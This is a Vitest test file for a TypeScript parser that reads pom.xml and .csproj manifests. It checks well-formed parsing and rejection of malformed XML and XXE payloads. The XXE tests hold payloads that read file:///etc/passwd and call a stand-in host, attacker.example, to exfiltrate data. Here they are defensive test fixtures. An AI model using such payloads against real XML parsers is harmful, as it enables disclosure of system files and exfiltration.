import { describe, expect, it, vi } from "vitest";

// ESM named exports are non-configurable, so `vi.spyOn(fs, "readFile")` against the real module
// throws ("Module namespace is not configurable in ESM") — `vi.mock` with `importOriginal` is
// this repo's own way around that (the module is replaced at the resolver level, not patched in
// place), giving genuine interception: if `safe-manifest-xml.ts` ever actually called through to
// one of these, the wrapped `vi.fn()` below would record it.
vi.mock("node:fs", async (importOriginal) => {
  const actual = await importOriginal<typeof import("node:fs")>();
  return { ...actual, readFile: vi.fn(actual.readFile), readFileSync: vi.fn(actual.readFileSync), open: vi.fn(actual.open) };
});
vi.mock("node:http", async (importOriginal) => {
  const actual = await importOriginal<typeof import("node:http")>();
  return { ...actual, request: vi.fn(actual.request), get: vi.fn(actual.get) };
});
vi.mock("node:https", async (importOriginal) => {
  const actual = await importOriginal<typeof import("node:https")>();
  return { ...actual, request: vi.fn(actual.request), get: vi.fn(actual.get) };
});

const fs = await import("node:fs");
const http = await import("node:http");
const https = await import("node:https");

const { ManifestXmlRejectedError, childText, findChild, findChildren, findDescendants, parseManifestXmlSafely } = await import("./safe-manifest-xml.js");

const WELL_FORMED_POM = `<?xml version="1.0" encoding="UTF-8"?>
<project>
  <groupId>com.acme</groupId>
  <artifactId>pricing</artifactId>
  <dependencies>
    <dependency>
      <groupId>com.acme</groupId>
      <artifactId>shared-utils</artifactId>
      <version>1.2.3</version>
    </dependency>
    <dependency>
      <groupId>org.apache.commons</groupId>
      <artifactId>commons-lang3</artifactId>
      <version>3.14.0</version>
    </dependency>
  </dependencies>
</project>
`;

describe("parseManifestXmlSafely", () => {
  describe("well-formed content", () => {
    it("parses a real pom.xml shape into a navigable element tree", () => {
      const root = parseManifestXmlSafely(WELL_FORMED_POM);

      expect(root.tag).toBe("project");
      expect(childText(root, "artifactId")).toBe("pricing");
      expect(childText(root, "groupId")).toBe("com.acme");

      const dependenciesEl = findChild(root, "dependencies")!;
      const dependencyEls = findChildren(dependenciesEl, "dependency");
      expect(dependencyEls).toHaveLength(2);
      expect(dependencyEls.map((d) => ({ groupId: childText(d, "groupId"), artifactId: childText(d, "artifactId") }))).toEqual([
        { groupId: "com.acme", artifactId: "shared-utils" },
        { groupId: "org.apache.commons", artifactId: "commons-lang3" },
      ]);
    });

    it("finds descendants at any nesting depth, not just direct children", () => {
      const nested = `<project><dependencyManagement><dependencies><dependency><artifactId>deep</artifactId></dependency></dependencies></dependencyManagement></project>`;
      const root = parseManifestXmlSafely(nested);
      const deps = findDescendants(root, "dependency");
      expect(deps).toHaveLength(1);
      expect(childText(deps[0]!, "artifactId")).toBe("deep");
    });

    it("decodes the five predefined XML entities in text content", () => {
      const root = parseManifestXmlSafely(`<project><name>Acme &amp; Co &lt;pricing&gt;</name></project>`);
      expect(childText(root, "name")).toBe("Acme & Co <pricing>");
    });

    it("leaves an unrecognized entity reference completely literal", () => {
      const root = parseManifestXmlSafely(`<project><name>&unknownEntity;</name></project>`);
      expect(childText(root, "name")).toBe("&unknownEntity;");
    });

    it("treats CDATA content as literal, never entity-decoded", () => {
      const root = parseManifestXmlSafely(`<project><note><![CDATA[raw & unescaped <text>]]></note></project>`);
      expect(childText(root, "note")).toBe("raw & unescaped <text>");
    });

    it("parses attributes (needed by later manifest kinds, e.g. .csproj's PackageReference Include=)", () => {
      const root = parseManifestXmlSafely(`<Project><ItemGroup><PackageReference Include="Newtonsoft.Json" Version="13.0.3" /></ItemGroup></Project>`);
      const packageRef = findChild(findChild(root, "ItemGroup")!, "PackageReference")!;
      expect(packageRef.attributes).toEqual({ Include: "Newtonsoft.Json", Version: "13.0.3" });
    });

    it("skips a leading XML declaration and comments outside the root element", () => {
      const root = parseManifestXmlSafely(`<?xml version="1.0"?>\n<!-- a comment --><project><artifactId>x</artifactId></project>`);
      expect(childText(root, "artifactId")).toBe("x");
    });
  });

  describe("malformed content", () => {
    it("rejects an unclosed tag", () => {
      expect(() => parseManifestXmlSafely(`<project><artifactId>x</project>`)).toThrow(ManifestXmlRejectedError);
    });

    it("rejects a mismatched end tag", () => {
      expect(() => parseManifestXmlSafely(`<project><artifactId>x</wrongTag></project>`)).toThrow(ManifestXmlRejectedError);
    });

    it("rejects content with no root element at all", () => {
      expect(() => parseManifestXmlSafely(`not xml at all`)).toThrow(ManifestXmlRejectedError);
    });
  });

  describe("XXE rejection (security-critical — docs/plans/plan-extend-graph.md Phase 9)", () => {
    it("rejects a DOCTYPE declaration with an external SYSTEM entity, verified by primitive interception", () => {
      // A classic XXE payload: declares an external entity resolving to a local file, then
      // references it in text content. If this parser ever gained real DTD/entity-expansion
      // support, the file read below would actually happen.
      const payload = `<?xml version="1.0"?>
<!DOCTYPE project [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<project><artifactId>&xxe;</artifactId></project>`;

      expect(() => parseManifestXmlSafely(payload)).toThrow(ManifestXmlRejectedError);

      // Zero calls across the WHOLE parse attempt — this parser has no code path that could ever
      // invoke any of these (it imports neither node:fs nor node:http/node:https at all), so this
      // also fails loudly if a future dependency swap silently reintroduces DTD/entity support.
      for (const mockFn of [fs.readFile, fs.readFileSync, fs.open, http.request, http.get, https.request, https.get]) {
        expect(mockFn).not.toHaveBeenCalled();
      }
    });

    it("rejects a bare SYSTEM http(s) external-entity payload the same way", () => {
      const payload = `<!DOCTYPE project [<!ENTITY xxe SYSTEM "http://attacker.example/exfiltrate">]><project>&xxe;</project>`;

      expect(() => parseManifestXmlSafely(payload)).toThrow(ManifestXmlRejectedError);
      expect(http.request).not.toHaveBeenCalled();
      expect(https.request).not.toHaveBeenCalled();
    });

    it("rejects a DOCTYPE with no ENTITY at all (still refuses to parse further)", () => {
      const payload = `<!DOCTYPE project SYSTEM "http://attacker.example/dtd"><project><artifactId>x</artifactId></project>`;
      expect(() => parseManifestXmlSafely(payload)).toThrow(ManifestXmlRejectedError);
    });

    it("does not reject a well-formed manifest with no DOCTYPE (the mitigation doesn't reject valid content)", () => {
      expect(() => parseManifestXmlSafely(WELL_FORMED_POM)).not.toThrow();
    });
  });
});
